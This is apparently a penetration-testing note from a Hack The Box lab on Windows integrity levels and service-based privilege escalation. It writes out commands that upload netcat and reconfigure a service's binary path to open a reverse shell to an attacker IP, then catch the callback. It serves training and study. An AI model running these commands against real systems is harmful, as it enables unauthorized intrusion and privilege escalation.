---
description: Understand Windows integrity levels and their impact on service interaction during privilege escalation.
icon: layer-group
hidden: true
noIndex: true
noRobotsIndex: true
tags:
  - windows-integrity-levels
  - whoami-groups
  - service-permissions
  - windows-privilege-escalation
layout:
  tags:
    visible: false
---

# Windows Integrity Levels

Windows integrity levels (`Low`, `Medium`, `High`, `System`) control how processes interact with other processes and securable objects. A `High` integrity context can enable local administrative actions when service permissions also allow them.

## Detection

```powershell
whoami /groups
```

<figure><img src="../../.gitbook/assets/image (2451).png" alt="Windows integrity level in whoami /groups output"><figcaption></figcaption></figure>

## Service Permission Check

A common path is to identify a modifiable service that runs under a more privileged account.

<figure><img src="../../.gitbook/assets/image (1102).png" alt="Windows service permission review"><figcaption></figcaption></figure>

Creating a new service may fail if the current user lacks sufficient rights:

```powershell
sc.exe create reverse binPath="C:/Users/svc-printer/Desktop/nc.exe -e cmd 10.10.14.26 443"
```

<figure><img src="../../.gitbook/assets/image (1105).png" alt="Service creation denied"><figcaption></figcaption></figure>

## Modify an Existing Service

Transfer `nc.exe`:

```bash
cp /home/jordan/Desktop/htb/artic/scripts/netcat/nc.exe .
```

```powershell
upload /home/jordan/Desktop/htb/return/content/nc.exe
```

<figure><img src="../../.gitbook/assets/image (1104).png" alt="Netcat transferred to the Windows target"><figcaption></figcaption></figure>

Change the service binary path:

```powershell
sc.exe config VMTools binPath="C:/Users/svc-printer/Desktop/nc.exe -e cmd 10.10.14.26 443"
```

<figure><img src="../../.gitbook/assets/image (1107).png" alt="Service binary path modified"><figcaption></figcaption></figure>

Restart the service:

```powershell
sc.exe stop VMTools
sc.exe start VMTools
```

Catch the callback:

```bash
sudo rlwrap nc -nlvp 443
```

<figure><img src="../../.gitbook/assets/image (1106).png" alt="Shell received through modified Windows service"><figcaption></figcaption></figure>

## Key Points

* Integrity level alone is not enough; service permissions matter too.
* Always confirm the service execution context before declaring a privilege escalation path.
